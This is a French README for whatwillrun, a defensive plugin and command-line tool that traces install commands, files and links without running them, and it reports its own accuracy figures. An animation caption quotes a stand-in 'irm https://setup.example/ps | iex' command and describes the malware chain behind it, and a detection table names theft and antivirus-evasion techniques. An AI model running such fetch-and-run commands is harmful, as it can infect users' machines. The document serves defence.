> [!WARNING]
> **En construction : ne vous en servez pas pour de vrai pour l'instant.** Je suis en train de construire whatwillrun : il change tous les quelques jours et se trompe encore. Regardez-le, essayez-le, [dites-moi ce qui ne va pas](https://github.com/a12-shift/whatwillrun/issues), mais ne laissez pas sa réponse décider de ce que vous ouvrez, installez ou lancez.

<div align="center">

# whatwillrun

**Voir ce qui va vraiment s'exécuter avant d'installer quelque chose.**

[![PyPI](https://img.shields.io/pypi/v/whatwillrun?color=orange)](https://pypi.org/project/whatwillrun/) [![CI](https://img.shields.io/github/actions/workflow/status/a12-shift/whatwillrun/ci.yml?branch=main&label=CI)](https://github.com/a12-shift/whatwillrun/actions/workflows/ci.yml) [![CodeQL](https://img.shields.io/github/actions/workflow/status/a12-shift/whatwillrun/codeql.yml?branch=main&label=CodeQL)](https://github.com/a12-shift/whatwillrun/actions/workflows/codeql.yml) [![Provenance](https://img.shields.io/badge/provenance-attested-brightgreen)](#le-vérifier-avant-de-linstaller) [![Python](https://img.shields.io/badge/python-%3E%3D3.11-brightgreen)](https://pypi.org/project/whatwillrun/) [![Licence : MIT](https://img.shields.io/badge/licence-MIT-yellowgreen)](LICENSE)

[Commencer](#commencer) · [Ce que vous pouvez lui donner](#ce-que-vous-pouvez-lui-donner) · [Le vérifier d'abord](#le-vérifier-avant-de-linstaller) · [Sans Claude](#sans-claude) · [Fiabilité](#fiabilité) · [Limites](#limites) · [Vie privée](#vie-privée) · [English](README.md)

<picture>
  <source media="(max-width: 600px)" srcset="docs/check-phone.fr.svg">
  <img src="docs/check.fr.svg" width="100%" alt="Quelqu'un donne my-game.zip à Claude et demande si c'est sûr. Un panneau se remplit à côté de la conversation : archive ZIP, 2 fichiers, aucune menace pour Microsoft Defender, jamais vu par VirusTotal. Puis le fichier est lu : il cherche les mots de passe enregistrés dans Chrome et Firefox, et les envoie dans un salon Discord. La réponse est STOP : ne l'ouvrez pas, et prévenez votre ami, dont le compte est peut-être volé.">
</picture>

<sub>Une vraie vérification, accélérée, de la copie inoffensive d'un piège courant. Quelques étapes ne sont pas montrées.</sub>

</div>

Vous allez ouvrir un fichier reçu sur Discord, installer une extension ou coller une commande donnée par un site. Demandez d'abord à Claude « c'est sûr ? ». whatwillrun démonte la chose **sans la lancer**, vous montre chaque étape, et répond **STOP**, **À VÉRIFIER** ou **RIEN TROUVÉ**. Le rapport dit si c'est un malware, de quel type, ce qu'il ferait sur votre PC, et ce qui n'a pas pu être contrôlé. Il n'écrit jamais « sûr ».

C'est un plugin pour [Claude Code](https://code.claude.com/docs/fr/overview), libre et gratuit. Pour les commandes d'installation, il existe aussi [un outil en ligne de commande](#sans-claude), sans IA.

## Commencer

1. Dans Claude Code, tapez :

   ```text
   /plugin install whatwillrun --marketplace a12-shift/whatwillrun
   ```

   Dans l'application de bureau : **+**, **Plugins**, **Add marketplace**, puis `a12-shift/whatwillrun`.

2. Tapez `/whatwillrun:setup`. Le guide montre ce que votre ordinateur a déjà, demande avant d'installer quoi que ce soit, et finit par un essai sur un piège inoffensif.

3. Donnez à Claude un fichier, un lien, une commande ou un projet, et demandez « c'est sûr ? ».

| Ce qu'il faut | À quoi ça sert | Sans ça |
|---|---|---|
| [uv](https://docs.astral.sh/uv/getting-started/installation/) | Fait tourner le plugin, avec Python | Rien ne marche |
| Des outils d'analyse, 117 Mo sous Windows | Ouvrir les archives et lire les programmes. Versions officielles, comparées à leur empreinte | Il voit moins de choses, et le dit |
| VirusTotal, facultatif | Ce que disent 70 antivirus. Une identité gratuite pour vous seul, sans compte | Les sources gratuites répondent quand même |

## Avec Claude Code

### Ce que vous pouvez lui donner

| Vous donnez | Ce qui est regardé |
|---|---|
| Un fichier | Son vrai type, ce qu'il cache, sa signature, ce que son code sait faire, ce qu'il lance quand on l'ouvre (macros, raccourcis, actions d'un PDF) |
| Un lien ou un mail | Les noms imités, les listes de sites dangereux, l'âge et le propriétaire du site, ce que la page demande, et si le fichier promis est vraiment là. La page est lue, jamais ouverte dans un navigateur |
| Une commande | Chaque script qu'elle va chercher, jusqu'au dernier programme |
| Un projet, un paquet, une extension, un serveur MCP | Ce qui se lance à l'installation, les ordres cachés pour une IA, les noms qui en copient un autre, les droits demandés, un retrait éventuel par le magasin |
| Une skill, un plugin | Tout cela, et ce qu'ils font faire à votre IA : chaque page et chaque script est lu comme du code qui s'exécute, même caché dans un document ou une image |
| Un outil risqué même sans virus : un activateur, un pilote, une application qui partage votre connexion, un cheat | S'il vole quelque chose et, à part, [ce qu'il vous coûte quand même](#risqué-sans-être-un-malware) |

### La route

1. **Identifier** : ce que c'est vraiment, quel que soit son nom.
2. **Ouvrir** : les archives, les installateurs et les documents sont démontés.
3. **Déjà connu ?** Les empreintes et les noms sont comparés à des sources publiques.
4. **Lire dedans** : des règles et des outils lisent le contenu, puis Claude lit les endroits qu'ils désignent. Quand un programme montre quelque chose de sérieux, ou qu'il est trop long pour être lu en entier, la route lit ses instructions autour des endroits qui comptent.
5. **D'où ça vient** : qui le publie, depuis quand, et si c'est bien le vrai.
6. **Juger** : est-ce un malware, et que se passera-t-il si vous le lancez ? Une preuve, ou deux signes sérieux de genres différents, donnent STOP. Un site récent ou un éditeur inconnu, jamais : c'est le contexte, et il donne À VÉRIFIER. Un contenu illisible interdit RIEN TROUVÉ, comme le silence d'une source qui aurait pu changer la réponse. VirusTotal et MalwareBazaar, facultatifs, sont simplement cités comme absents. Les registres de malwares connus se répètent : une seule réponse suffit.

Claude peut rendre la réponse plus sévère. Pour écarter un signe, il doit en écrire la raison, que vous voyez dans le rapport. Il ne peut jamais écarter une preuve ni l'avis des antivirus.

### Où la voir

| Vous utilisez Claude Code dans | Vous voyez |
|---|---|
| VS Code (extension 2.1.299 ou plus récente) | Le panneau à côté de la conversation |
| L'application de bureau, onglet Code (2.1.286 ou plus récente) | Le même panneau, sauf dans les sessions WSL et SSH |
| Un terminal (2.1.287 ou plus récent), y compris dans VS Code ou JetBrains | Le même panneau si la fenêtre fait 144 colonnes. Dans une plus petite, une ligne dit où en est l'analyse, et `/route` ouvre le panneau |
| `claude -p`, l'Agent SDK, certaines sessions dans le cloud | Pas de panneau. La réponse, et le rapport sous forme de page |

Le panneau montre d'abord ce qui compte : en rouge ce qui ne va pas, en orange ce qui mérite un coup d'œil, avec la source à chaque fois, et en vert le nombre d'étapes qui ont cherché un problème sans en trouver. Vert ne veut jamais dire sûr. Un bouton montre toutes les étapes.

Partout, la route entière est gardée dans une page, `report.html`, avec les preuves et la liste de ce qui a quitté votre ordinateur. Le panneau reste après un `/clear`, et `/route` le rouvre.

### Risqué sans être un malware

Certains outils ne volent rien et vous coûtent quand même quelque chose : un activateur, une application qui prête votre connexion à des inconnus, un programme qui contourne les limites d'un service avec vos comptes, un chargeur de pilotes, un cheat. Des voleurs de mots de passe s'y cachent souvent, ils sont donc vérifiés comme le reste, sans leçon de morale. Vous recevez deux réponses, jamais mélangées :

- **Est-ce un malware ?** Oui, aucun signe, ou pas tranché, avec les preuves. Une partie que personne n'a pu lire laisse la réponse à À VÉRIFIER.
- **Que fait-il quand même ?** Une protection de Windows coupée, un pilote qui a tous les droits, des numéros de série changés, un compte que le service peut fermer.

Un tel outil ne reçoit jamais RIEN TROUVÉ, même s'il ne vole rien. Le plugin n'aide pas à l'installer, et [rien de ce qu'il apprend](#il-apprend) ne peut adoucir cette réponse. Quand seuls des mots le désignent, la réponse dit « à confirmer », car un filtre ou une traduction peut contenir les mêmes mots.

### Il apprend

- **Sur votre ordinateur.** Ce qui a été jugé STOP le reste, et « la dernière fois, ça allait » ne compte jamais. Quand Claude trouve ce qu'aucune étape n'avait vu, il peut écrire une règle pour les vérifications suivantes. La règle doit reconnaître le piège, et elle est refusée si elle sonne aussi sur des fichiers ordinaires de votre ordinateur.
- **Avec vous.** Dites qu'une réponse était fausse, et pourquoi. La prochaine vérification de la même chose en tient compte.
- **Pour tout le monde, si vous voulez.** Voici ce qui se passe :
  1. Quand ça vaut la peine, et une seule fois par leçon, le panneau montre un bouton : un ticket est déjà écrit, dans votre langue. Il dit ce qui a été vérifié, ce que l'outil a répondu, ce qu'il aurait dû répondre et ce qui le montre. Il ne contient jamais votre nom, vos dossiers ni vos adresses privées. Pour un programme, il donne le nom et l'empreinte, pour que je puisse le retrouver ; pour un document ou un lien personnel, ni l'un ni l'autre.
  2. Vous appuyez dessus, ou vous dites oui à Claude. Le ticket s'ouvre sur GitHub, et vous appuyez sur **Create**. Il n'y a rien à écrire. Il est public, et rien ne part sans vous. Claude peut cacher le nom et l'empreinte si vous le demandez.
  3. Je refais le piège sous la forme d'une copie inoffensive et je vérifie que la version actuelle se trompe. Ensuite je la corrige, et je repasse toutes les attaques : aucune ne doit recevoir une réponse plus douce.
  4. La version suivante apporte la correction à tout le monde. Si vous avez coché la case du ticket, ses notes vous remercient par votre pseudo GitHub. Pour la recevoir sans y penser : `/plugin`, **Marketplaces**, whatwillrun, puis **Enable auto-update** (mise à jour automatique).

- **Avec un rapport entier.** Quand une vérification est finie, vous pouvez la partager. Le panneau montre d'abord tout ce que les autres liraient, sans le nom de votre session, vos dossiers ni rien sur votre PC. Claude peut aussi cacher le nom du fichier. Vous envoyez le rapport (`shared.html`) à un ami, jamais le fichier vérifié, ou vous collez son texte dans un Gist de votre compte GitHub. Il est à vous : c'est vous qui le publiez, et vous pouvez le retirer. Aucun site ne rassemble ces rapports. Les documents, les mails et les liens personnels restent chez vous.

Une leçon peut rendre une réponse plus sévère, jamais plus douce. Sinon, l'auteur d'un piège n'aurait qu'à apprendre à l'outil que son piège est sans danger.

### Quand un programme résiste

1. **Ici, sans le lancer.** VMProtect compresse le code d'un programme et le remet en place au démarrage. L'outil défait cette compression lui-même, puis lit ce qui en sort. Il dit combien de fonctions restent dans le langage privé de VMProtect.
2. **Ailleurs, sans rien envoyer.** Avec sa seule empreinte, on peut voir si quelqu'un l'a déjà fait tourner dans un bac à sable.
3. **Ailleurs, si vous le voulez.** Vous pouvez envoyer vous-même le fichier à un service qui le lance sur un ordinateur fait pour ça. La page dit d'abord le prix : ce que vous envoyez devient public. L'outil n'envoie jamais de fichier.

Si rien de mauvais n'apparaît, le doute reste : un malware peut remarquer qu'on l'observe.

### Outils et sources

Ce sont des outils qui existent déjà, dans une version fixe. Chaque téléchargement est comparé à une empreinte écrite dans [tools.json](skills/whatwillrun/references/tools.json).

| Outil | Ce qu'il fait ici |
|---|---|
| [Detect It Easy](https://github.com/horsicq/Detect-It-Easy) | Reconnaît le vrai type d'un fichier et ce qui protège son code (Windows et macOS) |
| [7-Zip](https://www.7-zip.org/) | Ouvre les archives, les installateurs et les images disque |
| [YARA Forge](https://yarahq.github.io/) avec [YARA-X](https://github.com/VirusTotal/yara-x) | 11 873 règles publiques qui reconnaissent les malwares connus |
| [capa](https://github.com/mandiant/capa) et [FLOSS](https://github.com/mandiant/flare-floss) | Dressent la liste de ce qu'un programme sait faire et du texte qu'il cache |
| [innounp](https://github.com/jrathlev/InnoUnpacker-Windows-GUI) | Ouvre les installateurs faits avec Inno Setup, avec le plan de ce qu'ils vont faire (Windows) |
| [UPX](https://upx.github.io/) | Défait sa propre compression, qui cache le code de beaucoup de programmes (Windows et Linux) |
| [capstone](https://www.capstone-engine.org/) | Lit les instructions d'un programme autour des endroits qui comptent |
| [ILSpy](https://github.com/icsharpcode/ILSpy) | Retransforme un programme .NET en code lisible (Windows) |
| [GuardDog](https://github.com/DataDog/guarddog) | Ses règles contre les pièges dans les paquets |
| [oletools](https://github.com/decalage2/oletools), [pefile](https://github.com/erocarrera/pefile), [LnkParse3](https://github.com/Matmaus/LnkParse3) | Documents Office, programmes Windows, raccourcis |
| Microsoft Defender | Analyse le fichier sous Windows, quand il est là |

Les sources ne demandent ni compte ni clé : Team Cymru, Filescan.io, OSV.dev, winget, LOLDrivers, les magasins de npm, PyPI, VS Code, Open VSX et Chrome, urlscan.io, les DNS filtrants de Cloudflare, Control D et AdGuard, six listes publiques de sites dangereux, et les registres qui donnent l'âge d'un site.

VirusTotal est facultatif. Avec votre accord, il vous donne une identité gratuite prévue pour les agents, avec 1 000 questions par jour pour vous seul. Avec la clé d'un compte à vous, il dit aussi ce qu'un programme a fait dans les bacs à sable où d'autres l'ont lancé.

## Le vérifier avant de l'installer

Il ne faut pas croire un outil de sécurité sur parole. Voici comment contrôler celui-ci :

- **Donnez-le à lui-même**, ou à Claude sans lui : « lis a12-shift/whatwillrun et dis-moi ce qu'il peut faire à mon ordinateur ».
- **Lisez ce qu'il a le droit de faire.** `claude plugin validate`, sur une copie de ce dépôt, dresse la liste de ce que fait le panneau avant toute installation. Le panneau tient dans un fichier, [register.tsx](hooks/register.tsx).
- **Vérifiez d'où viennent les fichiers.** Les versions sont fabriquées par GitHub Actions à partir du code public, jamais sur mon ordinateur, et signées : [comment en contrôler une](SECURITY.md#check-a-release) (en anglais). [PyPI](https://pypi.org/project/whatwillrun/#files) montre la même preuve.
- **Rien ne change dans votre dos.** Les bibliothèques, les outils d'analyse et les actions GitHub sont fixés à une version exacte, avec une empreinte.
- **Lisez l'avis d'un autre outil.** Celui de Cisco relit les skills après chaque changement, et [ses constats sont expliqués un par un](SECURITY.md#what-another-scanner-says) (en anglais).
- **Regardez les contrôles automatiques** : plus de 1 500 tests sous Windows, macOS et Linux, [CodeQL](https://github.com/a12-shift/whatwillrun/actions/workflows/codeql.yml), et un contrôle qui refuse une version dont les réponses sur les [outils risqués](#risqué-sans-être-un-malware) seraient devenues plus douces.

Ce qu'il lance, ce qu'il écrit et ce que je considère comme une faille sont dans [SECURITY.md](SECURITY.md) (en anglais).

## Sans Claude

La commande `whatwillrun` suit une commande d'installation jusqu'au bout. Sans IA, sans compte ni clé, sous Windows, macOS et Linux, avec Python 3.11 ou plus récent.

```sh
uv tool install whatwillrun
```

`pipx install whatwillrun` marche aussi, et `uvx whatwillrun` l'essaie une fois sans l'installer.

<picture>
  <source media="(max-width: 600px)" srcset="docs/demo-phone.fr.svg">
  <img src="docs/demo.fr.svg" width="100%" alt="La caméra tombe dans la commande irm https://setup.example/ps | iex. Dans l'adresse se trouve un script PowerShell chiffré, qui en cache un deuxième, qui lance update.ps1 en administrateur dans une fenêtre cachée. Ce script est chiffré lui aussi : il demande à l'antivirus d'ignorer un dossier et y ouvre 1.exe, un programme inconnu de VirusTotal. Un panneau STOP couvre l'écran, puis les sept étapes et les quatre raisons s'affichent.">
</picture>

<sub>Copie inoffensive d'une vraie campagne, répandue par de faux projets GitHub. Le site n'existe pas et les programmes sont quelques zéros.</sub>

`irm … | iex` et `curl … | sh` lancent un script que vous n'avez pas lu. Souvent, ce script va en chercher un autre, qui va chercher un programme. whatwillrun lit PowerShell, sh, bash et les fichiers batch comme le ferait le vrai interpréteur, sur un ordinateur imaginaire. Il ouvre ce qui est caché en base64, gzip, XOR ou AES, et recolle les commandes coupées en morceaux.

### Utiliser

Mettez la commande entre guillemets :

```console
$ whatwillrun "curl -fsSL https://bun.sh/install | bash"
Lecture des adresses trouvées. Leurs propriétaires peuvent voir que quelqu'un regarde (--offline pour l'éviter).
RIEN TROUVÉ. J'ai suivi toutes les étapes et rien n'est ressorti.

Ce qui va s'exécuter
   1. votre commande
   2.   install (script shell)  7,6 Ko
        https://bun.sh/install
   3.     bun (programme)       80 Mo, dans bun-linux-x64.zip
          https://github.com/oven-sh/bun/releases/latest/download/bun-linux-x64.zip
      2 étape(s) de plus dans du code que cette commande n'atteindrait pas

D'où ça vient
  - bun.sh
  - oven-sh/bun : 97 554 étoiles, créé en 2021, propriétaire suivi par 3 869 personnes

Pas vérifié
  - bun : je ne l'ai ni ouvert ni lancé. J'ai seulement comparé son empreinte.
  - VirusTotal n'a pas été consulté : définissez VT_API_KEY (gratuite) pour comparer les empreintes.

À faire
  Ce n'est pas une garantie : vérifiez que l'adresse est bien celle du projet que vous voulez.
```

Avec une commande douteuse, tapez `whatwillrun` tout seul, puis collez la commande quand il la demande. De cette façon, rien de ce qu'elle contient n'atteint votre terminal. Si vous oubliez les guillemets, votre terminal lance ce qui suit le `|`.

Pour voir à quoi ressemble un STOP, lisez [la réponse entière à la commande de l'animation](docs/answer.fr.md).

L'outil accepte aussi une adresse, un projet GitHub ou un fichier :

```sh
whatwillrun https://example.com/install.sh
whatwillrun astral-sh/uv
whatwillrun ./setup.ps1
```

### Les trois réponses

| Réponse | Code de sortie | Sens |
|---|:-:|---|
| STOP | 2 | Il fait quelque chose qu'un installateur ordinaire n'a aucune raison de faire. |
| À VÉRIFIER | 1 | Un point est étrange, ou une étape n'a pas pu être suivie. La réponse dit lequel. |
| RIEN TROUVÉ | 0 | Chaque étape a été suivie ou reconnue, et rien n'est ressorti. Ce n'est pas une garantie. |

Le code 3 veut dire que le contrôle lui-même a échoué.

### Options

| Option | Effet |
|---|---|
| `--deep` | Cherche la raison d'une alerte (voir plus bas) |
| `--infected` | Dit quoi faire si vous avez déjà lancé la commande |
| `--json` | Donne le rapport complet en JSON |
| `--offline` | Lit seulement le texte et ne contacte personne |
| `--lang fr`, `--lang en` | Choisit la langue de la réponse (par défaut, celle de votre système) |
| `--shell powershell`, `shell` ou `batch` | Corrige le langage de la commande quand l'outil l'a mal deviné |

### Est-ce une fausse alerte ?

Les antivirus accusent souvent des outils honnêtes. `--deep` regarde si les grands antivirus sont d'accord, si le nom qu'ils donnent est celui du projet lui-même, et si le fichier a été publié par le compte qui publiait déjà les versions précédentes.

```sh
whatwillrun --deep SpecterOps/SharpHound
```

Il faut une [clé VirusTotal](#clés-facultatives) : sans sa réponse, un STOP reste un STOP.

Si tout cela explique l'alerte, le STOP devient À VÉRIFIER, avec l'explication. Il ne devient jamais RIEN TROUVÉ. Ce qui est écrit dans un script, comme un antivirus coupé ou des mots de passe volés, n'est jamais excusé, quel que soit son auteur. Une signature valide ou un bac à sable qui dit « inoffensif » ne comptent pas non plus en sa faveur, parce que j'ai mesuré que des malwares les ont aussi.

### Clés facultatives

Les trois sont gratuites et lues dans l'environnement.

| Variable | Ce qu'elle ajoute |
|---|---|
| `VT_API_KEY` | Ce que les antivirus de [VirusTotal](https://docs.virustotal.com/docs/please-give-me-an-api-key) disent d'un programme |
| `ABUSECH_AUTH_KEY` | La collection de malwares de [MalwareBazaar](https://auth.abuse.ch/), pour un usage non commercial seulement |
| `GITHUB_TOKEN` | Plus de 60 questions par heure à GitHub |

## Ce qu'il repère

| | Par exemple |
|---|---|
| Code caché | chiffré avec sa clé juste à côté, rangé dans une image, envoyé par un serveur DNS, chargé seulement en mémoire |
| Antivirus contourné | antivirus coupé, programme lancé depuis un dossier qu'il a reçu l'ordre d'ignorer, archive dont le mot de passe est dans le script |
| Leurres | faux captchas qui demandent « Windows + R » (ClickFix), noms de site avec des lettres ressemblantes, page qui montre autre chose aux navigateurs |
| Vol | mots de passe, clés ou portefeuilles lus puis envoyés, clavier enregistré, fausse fenêtre de mot de passe |
| Prise de contrôle | contrôle à distance, clé SSH ajoutée pour plus tard, programme qui démarre avec l'ordinateur |
| Dégâts | disque, sauvegardes ou dossiers du système effacés |
| Mauvaise réputation | malware connu, compte GitHub sans aucun passé, signature retirée par celui qui l'avait délivrée |

Les signaux les plus forts donnent STOP à eux seuls. Pour les autres, il en faut deux de genres différents, parce que certains installateurs honnêtes font une de ces choses. La liste complète est dans [docs/signals.md](docs/signals.md) (en anglais).

## Comment ça marche

1. Il retire ce qui cache le texte, comme les caractères invisibles et les lettres d'un autre alphabet.
2. Il lit le script et calcule les variables, les conditions, les fonctions et ce qu'afficheraient `sed`, `grep` ou `awk`.
3. Il va chercher ce que le script serait allé chercher, l'ouvre si c'est encodé ou compressé, et recommence avec.
4. Il compare l'empreinte de chaque programme avec VirusTotal, MalwareBazaar ou le registre gratuit de Team Cymru. Si personne ne connaît le programme, il cherche dans le catalogue de winget le même fichier, ou l'endroit où son éditeur dépose ses programmes.
5. Il pèse les signaux et ce qui manque. Une étape qu'il n'a pas pu suivre interdit la réponse RIEN TROUVÉ.

La commande `whatwillrun` ne contient aucun code capable de lancer un programme ou d'écrire un fichier, et un test le vérifie. Le plugin lance les outils d'analyse de [la liste](#outils-et-sources), git, gh et l'antivirus du système, jamais ce qu'il vérifie.

## Fiabilité

Les réponses ci-dessous sont des premiers essais, sur des commandes et des fichiers que l'outil n'avait jamais rencontrés, avec les versions 0.1 et 0.2. Pour les programmes et les malwares, il n'a reçu que l'empreinte. Pour les commandes d'installation, chaque programme était déclaré sain, afin de mesurer seulement la lecture des scripts :

| | Nombre | STOP | À VÉRIFIER | RIEN TROUVÉ |
|---|--:|--:|--:|--:|
| Commandes d'installation de projets connus | 62 | 1 | 19 | 42 |
| Programmes officiels, avec les clés | 115 | 2 | 39 | 74 |
| Installateurs Windows officiels, sans clé | 100 | 0 | 42 | 58 |
| Copies inoffensives d'attaques connues | 55 | 11 | 34 | 10 |
| Malwares déjà publiés, avec les clés | 135 | 71 | 63 | 1 |
| Malwares des deux derniers jours, sans clé | 100 | 7 | 93 | 0 |

Ses erreurs : un STOP sur winutil et sur deux programmes officiels que plus de 30 antivirus signalent, trois installateurs à RIEN TROUVÉ alors qu'il avait manqué une étape, et onze pièges qu'il n'a pas vus. Je les ai corrigées, les deux programmes officiels seulement dans la 0.5.0. Les deux lignes avec les clés suivaient l'ancienne règle, où un nombre d'antivirus valait preuve : avec les mêmes réponses, la 0.5.2 donne STOP à 17 des 135 malwares, ceux que quelqu'un a analysés et donnés à MalwareBazaar, et à aucun des 115 programmes officiels.

**La version 0.4.0, sur les mêmes listes**, mesurée à nouveau le 23 décembre 2026 sans aucune clé :

| | Nombre | STOP | À VÉRIFIER | RIEN TROUVÉ |
|---|--:|--:|--:|--:|
| Commandes d'installation de projets connus | 103 | 0 | 15 | 88 |
| Installateurs Windows officiels | 100 | 0 | 34 | 66 |
| Copies inoffensives d'attaques connues | 55 | 44 | 11 | 0 |
| Malwares de deux jours | 100 | 7 | 93 | 0 |

Ces résultats corrigés sont flatteurs, puisque j'avais vu les listes. Avec un script que l'outil n'a jamais rencontré, attendez-vous plutôt au premier tableau. Avec une clé gratuite de VirusTotal et l'empreinte seule, aucun des 100 malwares ne reçoit STOP, et aucun ne reçoit RIEN TROUVÉ. C'était 44 avec la 0.5.0 : depuis la 0.5.2, l'avis des antivirus demande de regarder et ne prouve jamais rien tout seul. Il faut avoir lu quelque chose dans le fichier.

Attendez-vous donc à voir souvent À VÉRIFIER, même pour de bons projets. La raison habituelle est une version si récente que presque personne ne l'avait envoyée à VirusTotal. L'outil ne peut pas les excuser, car 6 des 100 malwares n'étaient signalés par aucun antivirus non plus.

Ces chiffres concernent la commande. **Le plugin, lui, lit les fichiers.** La version 0.5.0, sur des fichiers qu'elle n'avait jamais rencontrés, sans aucune clé et avant que Claude lise quoi que ce soit :

| | Nombre | STOP | À VÉRIFIER | RIEN TROUVÉ |
|---|--:|--:|--:|--:|
| Malwares reçus dans les dernières heures | 60 | 8 | 52 | 0 |
| Installateurs honnêtes de la semaine | 49 | 0 | 40 | 9 |

Sur des skills, la version 0.5.2 donne 26 STOP et 4 À VÉRIFIER à 30 copies inoffensives de pièges connus, et aucun STOP et 8 À VÉRIFIER à 276 skills honnêtes que j'avais gardées de côté pendant que je corrigeais les règles.

Aucun malware de ce tableau n'est passé pour sain et aucun fichier honnête n'a été accusé, mais les règles seules hésitent la plupart du temps. Ce que Claude trouve en lisant n'est pas dans ce tableau.

La méthode, les résultats bruts et chaque erreur sont dans [docs/measures.md](docs/measures.md) (en anglais). Pour refaire la mesure des attaques, clonez le projet et lancez `uv run python bench/run.py attacks`. Elle ne contacte personne et prend une seconde.

## Limites

- Sans Claude Code, il n'ouvre pas les programmes. Si le seul problème est dans un `.exe` tout neuf, vous lirez « inconnu de VirusTotal », ce qui est une raison d'attendre et rien de plus.
- Sans Claude Code, il nomme les paquets npm, pip, winget et Docker sans les ouvrir.
- En Python, JavaScript et VBScript, il cherche seulement des signes connus.
- Il fait confiance au site d'un éditeur que winget connaît depuis un an. Si ce site a été piraté ce matin, le nouveau fichier a l'air normal. La réponse le précise.
- Il ne reconnaît pas toutes les copies d'un projet connu. `--deep` vous prévient quand un projet reprend le nom d'un autre bien plus connu, mais une copie peut choisir un autre nom.
- Un fichier caché derrière une connexion ou une clé de licence est hors de portée. Le plugin le dit, et vous demande le fichier.
- Rien n'est lancé, même dans un bac à sable. Un programme verrouillé avec VMProtect, jusqu'à la version 3.10, est ouvert sans être lancé, et le rapport compte les fonctions qui restent illisibles. Les autres verrous (Themida, Enigma, un VMProtect plus récent) restent fermés : le programme reçoit À VÉRIFIER, et Claude vous propose [d'aller plus loin](#quand-un-programme-résiste).
- Un site peut envoyer une page à l'outil et une autre à vous. L'outil demande deux fois, comme la commande puis comme un navigateur, et il vous prévient si les réponses diffèrent, mais un attaquant soigneux peut encore choisir selon le pays ou l'heure.

## Vie privée

Il n'y a pas de statistiques, et la commande `whatwillrun` n'écrit rien sur votre disque. VirusTotal, MalwareBazaar et Team Cymru reçoivent des empreintes, jamais de fichier. Les sites de la commande sont vraiment contactés, donc le propriétaire d'un piège peut voir que quelqu'un l'a regardé. `--offline` ne contacte personne.

Le plugin garde ses rapports, ses outils et ce qu'il a appris dans `~/.whatwillrun`, et l'identité VirusTotal dans `~/.config/vtai` si vous l'avez acceptée. Il efface ses copies des fichiers une fois l'analyse finie. Il envoie des empreintes, des noms de sites, de paquets et de projets, et à VirusTotal l'adresse d'un lien, jamais un fichier. Les liens qui ont une partie personnelle, comme un colis ou un mot de passe à changer, ne sont pas visités sans votre accord, et seul le nom de leur site est donné. Quand GitHub ne répond plus aux questions anonymes, il passe par `gh` si vous l'avez et y êtes connecté. Un rapport n'est public que si vous le publiez vous-même. Chaque rapport dit ce qui a été demandé, et à qui. Ce que Claude lit part chez Anthropic, comme le reste de la conversation.

<details>
<summary>Qui est contacté, avec quoi et quand</summary>

| Qui | Ce qu'il reçoit | Quand |
|---|---|---|
| Les sites écrits dans la commande et dans ses scripts | Une demande ordinaire, avec votre adresse IP et le nom du programme qui l'aurait faite (PowerShell, curl, un navigateur) | Toujours, sauf avec `--offline` |
| GitHub | Le nom des projets rencontrés en chemin. Avec `--deep`, une recherche des projets du même nom | Pareil |
| VirusTotal | Des empreintes, jamais de fichier | Seulement si vous définissez `VT_API_KEY` |
| [MalwareBazaar](https://bazaar.abuse.ch/), une collection de malwares | Les empreintes des programmes, jamais de fichier | Seulement si vous définissez `ABUSECH_AUTH_KEY`, quand VirusTotal n'a pas déjà reconnu un malware |
| [Team Cymru](https://hash.cymru.com/), par le DNS de Cloudflare | Les empreintes des programmes, jamais de fichier | Quand VirusTotal n'a pas de clé, plus de réponse pour la journée, ou n'a jamais vu le fichier |
| [winget](https://github.com/microsoft/winget-pkgs), le catalogue de Microsoft | Un téléchargement de son index (4 Mo), puis les fiches de quatre logiciels au plus dont le nom ressemble. GitHub dit depuis quand une fiche existe | Quand aucun antivirus ne signale un programme et que rien ne le garantit |

</details>

## Projets voisins

D'autres outils protègent des mêmes commandes :

- [tirith](https://github.com/sheeki03/tirith) s'installe dans votre terminal et bloque une commande dangereuse quand vous la tapez ou la collez.
- [vet](https://github.com/vet-run/vet) montre ce qui a changé dans un script depuis la dernière fois, le passe dans un linter, puis demande avant de le lancer.
- [soothsay](https://github.com/rijuld/soothsay) dit en anglais simple ce que ferait un script shell, suit les scripts qu'il télécharge, jusqu'à trois niveaux, et peut arrêter un agent.
- [safe](https://github.com/forloopcodes/safe) donne à un installateur une note de risque d'après son code, les failles connues et la réputation de son site.

J'ai écrit whatwillrun parce que je voulais PowerShell en plus du shell, les scripts chiffrés ouverts, la chaîne suivie jusqu'aux programmes, et les erreurs publiées avec les résultats. Contrairement à vet, soothsay et safe, il ne lance jamais la commande à votre place, même après un contrôle.

Ceux-ci regardent autre chose :

- [GuardDog](https://github.com/DataDog/guarddog) regarde dans les paquets PyPI et npm.
- [SkillSpector](https://github.com/NVIDIA/SkillSpector), [agent-scan](https://github.com/snyk/agent-scan), [skill-scanner](https://github.com/cisco-ai-defense/skill-scanner) et [repo-forensics](https://github.com/alexgreensh/repo-forensics) lisent les skills d'agents et les serveurs MCP.
- [lurecheck](https://github.com/sadougu/lurecheck) reconnaît les faux projets GitHub.
- [aeppo](https://github.com/emanuellzoe/aeppo) examine un projet avant que vous l'ouvriez, et ce qui est déjà installé.

## Contribuer

Une réponse fausse est ce que vous pouvez m'envoyer de plus utile. Avec le plugin, dites à Claude que la réponse était fausse : le ticket est écrit pour vous. Sinon, [ouvrez un ticket](https://github.com/a12-shift/whatwillrun/issues/new/choose) avec la commande. [CONTRIBUTING.md](CONTRIBUTING.md) explique comment préparer le projet et comment le code est rangé. Si vous avez trouvé une façon de tromper l'outil, lisez d'abord [SECURITY.md](SECURITY.md).

## Licence

[MIT](LICENSE). Les images utilisent la police JetBrains Mono, sous [Open Font License](docs/font-license.txt).
